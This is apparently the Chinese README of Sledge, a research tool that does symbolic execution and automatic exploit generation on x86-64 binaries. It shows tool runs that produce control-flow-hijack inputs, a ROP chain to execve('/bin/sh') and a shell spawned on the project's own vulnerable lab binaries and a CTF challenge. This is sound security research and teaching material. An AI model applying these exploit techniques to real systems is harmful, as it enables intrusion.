# Sledge

[![tests](https://github.com/watanabe-hsad/sledge/actions/workflows/ci.yml/badge.svg)](https://github.com/watanabe-hsad/sledge/actions/workflows/ci.yml)

[English](README.md) | **中文**

**面向真实 x86-64 二进制的符号执行与利用自动生成 —— 支持 Mach-O 与静态 ELF，
全部从零实现。** 自带 Mach-O/ELF 加载器、x86-64 解码器、CPU 解释器、位爆破器
和 CDCL SAT 求解器，不依赖 capstone、unicorn、angr、z3。

给它一个编译好的漏洞程序，它会给出精确的输入字节，接管保存的返回地址或函数
指针；然后把同一组字节交给**真 CPU** 回放——二进制自己打印 flag，或者弹出 shell。

```
$ python3 -m sledge run targets/bin/stack_smash --goal hijack:win
[+] PATH FOUND: control-flow hijack -> rip = 0x1000002d0 (win)
    input      : 3f000000000000000000000000000000000000000000000000d00200000100...
    controlled : input bytes [25, 26, 27, 28, 29, 30, 31, 32]
    verified   : yes -- concrete x86-64 run executed 0x1000002d0
    stdout     : 'FLAG{x64_owned}\n'
    cost       : 65 states, 64 forks, 128 feasibility queries, 0 conflicts, 0.04s
```

```
$ python3 -m sledge run targets/linux/bin/getit_port --goal hijack:give_shell \
      --engine concolic --input-size 64
[+] PATH FOUND: control-flow hijack -> rip = 0x401000 (give_shell)
    controlled : input bytes [40, 41, 42, 43, 44, 45, 46, 47]
    verified   : yes -- concrete x86-64 run execve syscall reached
    cost       : 1 states, 0 forks, 0 feasibility queries, 0 conflicts, 0.03s
```

## 结果

| 靶标 | 格式 | 漏洞类型 | 引擎 | 目标 | 代价 | 真机证明 |
|---|---|---|---|---|---|---|
| `stack_smash` (-O0) | Mach-O | 无界栈拷贝 | fork | `hijack:win` | 65 状态 / 0.04 s | `FLAG{x64_owned}` |
| `stack_smash_O1` | Mach-O | -O1 部分覆盖 | fork | `hijack:win` | 85 状态 / 0.15 s | `FLAG{x64_owned}` |
| `dispatch` | Mach-O | 函数指针溢出 | fork | `hijack:win` | 65 状态 / 0.04 s | `FLAG{x64_dispatch}` |
| `license` | Mach-O | 32 位哈希校验 | fork | `reach:win` | 2 状态 / 0.006 s | `FLAG{x64_cracked}` |
| `pointer_call` | ELF | 符号化地址间接调用 | **concolic** | `hijack:win` | 1 路径 / 0.002 s | `FLAG{symaddr}` |
| `getit_port` | ELF | CSAW 2018 `get_it` | **concolic** | `hijack:give_shell` | 1 路径 / 0.02 s | shell → `PWNED` |
| `mul_overflow` | ELF | 校验 n、拷贝 4n | fork | `hijack:win` | 118 状态 / 0.04 s | `FLAG{mul_overflow}` |
| `heap_overflow` | ELF | 相邻对象溢出 | fork | `hijack:win` | 1 状态 / 0.001 s | `FLAG{heap_overflow}` |
| `rop_only` | ELF | 无 win，ROP → execve | **rop** | `rop` | offset 72 / 9 字 | shell → `PWNED` |

`python3 bench/run.py` 会跑完整语料（包含一条 fork 引擎的故意拒绝），生成
[`bench/RESULTS.md`](bench/RESULTS.md)。

随机搜索基线（`sledge fuzz`）：每个目标随机 2 万次输入，**0** 次命中；它把栈
溢出砸崩了 12,213 次，却从未把崩溃变成可控跳转。

## 符号化地址

fork 引擎只执行内存地址为常量的路径；像 `*(void **)(payload + off)` 这样
`off` 由输入决定的读取，会让该路径以 `unsupported` 中止——这是纯位向量引擎
的诚实边界。

Sledge 为此增加了 **concolic 引擎**：执行时仍然全程跟踪 64 位位向量，但所有
必须具体化的操作数（访存地址、syscall 参数、移位计数）都在输入模型下求值。
路径结束时用求解器精化模型，并从初始状态**重放整条路径**——模型一变，所有
地址都会重新求值。

```
$ python3 -m sledge run targets/linux/bin/pointer_call --goal hijack:win --input-size 72
[-] no path found (exhausted)          # fork 引擎：符号化地址

$ python3 -m sledge run targets/linux/bin/pointer_call --goal hijack:win \
      --engine concolic --input-size 72
[+] PATH FOUND: control-flow hijack -> rip = 0x401028 (win)
    controlled : input bytes [8, 9, 10, 11, 12, 13, 14, 15]
    verified   : yes -- concrete x86-64 run executed 0x401028
    stdout     : 'FLAG{symaddr}\n'
```

可靠性仍然由同一套机制保证：任何结论都必须先在具体解释器（以及真机）上回放。
这是 concolic 具体化，不是数组理论——边界一节写得很明确。

## ROP 合成：没有 win 函数

当二进制里没有现成的目标函数，Sledge 自己拼链：

```
$ python3 -m sledge rop targets/linux/bin/rop_only
[+] ROP chain -> execve("/bin/sh"): rip offset 72
    0x1001240  g_pop_rdi
    0x1000190  g_binsh
    0x1001242  g_pop_rsi
    0x10022f0  g_argv
    0x1001244  g_pop_rdx
    0x0
    0x1001246  g_pop_rax
    0x3b
    0x1001248  g_syscall
    verified   : yes -- concrete execve (rax=59)
```

1. **gadget**：从可执行段的**每个字节偏移**开始解码（gadget 本来就可能从指令中间开始）；
2. **覆盖偏移**：由符号执行给出——引擎精确报告哪些输入字节落在保存的 RIP 上（这里是 72）；
3. 布局链条，在具体解释器上回放，校验 `execve`、`rax=59`、`rdi -> "/bin/sh"`；
   `sledge rop --native` 再把同一 payload 交给真 CPU，shell 执行 `echo PWNED`。

## 真实 CTF：CSAW 2018 Quals `get_it`

`challenges/csaw2018_getit/` 收录了该题的公开源码：`main` 里 32 字节的 `gets()`
缓冲区，以及执行 `system("/bin/sh")` 的 `give_shell()`。原题二进制是**动态链接
的 glibc 程序**，本加载器明确拒绝（无 dyld/ld.so、无 libc）。因此我们把**未修改
的原题源码**链接到 `runtime.c`——一个只用 Linux 原始 syscall 实现的
`_start`/`gets`/`puts`/`system`。

```
$ python3 -m sledge run targets/linux/bin/getit_port --goal hijack:give_shell \
      --engine concolic --input-size 64
[+] PATH FOUND: control-flow hijack -> rip = 0x401000 (give_shell)
    controlled : input bytes [40, 41, 42, 43, 44, 45, 46, 47]
    verified   : yes -- concrete x86-64 run execve syscall reached
```

偏移 32+8 是引擎自己算出来的。把同一份 payload 交给真机（Docker，x86-64）回放，
shell 被拉起并执行 stdin 里剩下的命令：

```
$ cat payload.bin; echo 'echo PWNED' | docker run --rm -i --platform linux/amd64 \
    -v $PWD:/w:ro -w /w alpine:3.20 ./getit_port
Do you understand gets?
PWNED
```

## 架构

```mermaid
flowchart LR
    BIN["Mach-O · 静态 ELF"] --> L["加载器<br/>段 · 符号"]
    L --> D["x86-64 解码器<br/>ModRM/SIB/REX/rip-rel"]
    D --> C["具体解释器<br/>位精确 flags · syscall"]
    D --> S["符号执行<br/>64 位位向量"]
    S --> F["fork 探索器<br/>可行性剪枝"]
    S --> CO["concolic 探索器<br/>模型驱动地址具体化"]
    F --> BB["位爆破 → CDCL 求解器"]
    CO --> BB
    BB -->|模型| I["输入字节"]
    I --> C
    C -->|"执行到目标 / execve"| P["已验证的证明"]
    C -. "差分测试" .-> R["真 CPU（Rosetta / Linux）"]
    D -. "指令边界 oracle" .-> O["objdump / llvm-objdump"]
```

**加载器**（`macho.py`、`elf.py`）把段、节、符号、入口解析成统一接口；动态
可执行文件直接拒绝而不是近似。**解码器**（`x86.py`）覆盖编译器实际生成的整数
指令子集。**CPU**（`cpu.py`）实现位精确的 CF/PF/AF/ZF/SF/OF、子寄存器写入语义，
以及 macOS/Linux 两套 syscall ABI（`read`/`write`/`exit`/`execve`）。**引擎**
（`sym.py`）共享同一套指令语义：fork 探索器处理具体地址，concolic 探索器处理
符号化地址。

## 验证：三个独立 oracle

| oracle | 范围 | 结果 |
|---|---|---|
| `objdump` / `llvm-objdump` | 9 个二进制的每一条指令边界 | **724/724** 精确一致 |
| 真 x86-64 CPU（Rosetta） | 解释器 vs 硬件，4 个 Mach-O × 100 组输入 | **400/400** 一致 |
| 真 x86-64 CPU（Linux/Docker） | 自动生成的利用 | 打印 flag / 弹出 shell |
| 具体回放 | 每一个报告的结论 | 只有 `verified=yes` 才会被接受 |

```
$ python3 -m unittest discover -s tests -t .
Ran 42 tests in 2.3s
OK
```

CI 跑在 Linux 上：用 gcc 重建 ELF 靶标，运行完整测试（ELF 用例直接真机执行），
并跑所有 demo。Mach-O 的原生测试需要 macOS + Rosetta，在其他平台自动跳过；
仓库中的 Mach-O 靶标就是 `targets/build.sh` 的原始产物。

## 用法

```bash
# Mach-O 靶标
sh targets/build.sh
python3 -m sledge info   targets/bin/stack_smash
python3 -m sledge disasm targets/bin/stack_smash
python3 -m sledge run    targets/bin/stack_smash --goal hijack:win
python3 -m sledge run    targets/bin/license     --goal reach:win

# Linux ELF 靶标（macOS 上用 Docker，Linux 上直接用 gcc）
sh targets/linux/build.sh
python3 -m sledge run targets/linux/bin/pointer_call --goal hijack:win \
        --engine concolic --input-size 72
python3 -m sledge run targets/linux/bin/getit_port --goal hijack:give_shell \
        --engine concolic --input-size 64
python3 -m sledge rop targets/linux/bin/rop_only --native

# 交叉验证
python3 -m sledge diff targets/bin/stack_smash --trials 200
python3 -m sledge fuzz targets/bin/license --goal reach:win --trials 20000
```

目标：`hijack`、`hijack:符号`、`reach:符号`、`execve`。`--json` 输出完整证据
（输入 hex、目标地址、可控字节偏移、回放结果、求解器统计）。
`--engine concolic` 启用模型驱动的地址具体化。

## 支持的指令子集

`mov`、`lea`、`add/adc/sub/sbb/and/or/xor/cmp/test`、`inc/dec/neg/not`、
`shl/shr/sar`（常量计数）、`imul`、`movzx`、`movsx`、`movsxd`、
`cdqe/cwde/cqo/cdq`、`setcc`、`cmovcc`、`push/pop`、`call/ret/jmp/jcc/leave`、
`nop`（含多字节）、`syscall`。内存：fork 模式下必须是具体地址；concolic 模式
下由模型具体化。

## 边界（有意为之，代码强制）

* **不支持动态链接。** glibc/ld.so 启动超出范围；原版 `get_it` 二进制无法加载，
  只能加载 freestanding 移植版。ELF 支持仅限静态 `ET_EXEC`。
* **符号化地址走 concolic，而不是数组理论。** 数组通过模型下重执行处理，而不是
  SMT 数组求解；路径爆炸由 `--max-paths` 约束。
* 无 SSE/x87/浮点，无 `div`/`idiv`，无一操作数 `imul`；不支持的指令会中止路径
  并计入统计。
* syscall 仅 `read`/`write`/`exit`/`execve`；只有 `read(0, ...)` 被符号化。
* **ROP 规划器针对 `execve("/bin/sh")`**：需要 `pop rdi/rsi/rdx/rax; ret` 与
  `syscall; ret`，以及 `/bin/sh` 字符串；它不是通用 ROP 编译器。
* 单线程、单求解器；分叉时复制稀疏内存映射。
* 它不是 angr 的替代品：一个可审计的小引擎，每个结论都要过独立 oracle。

MIT 协议。
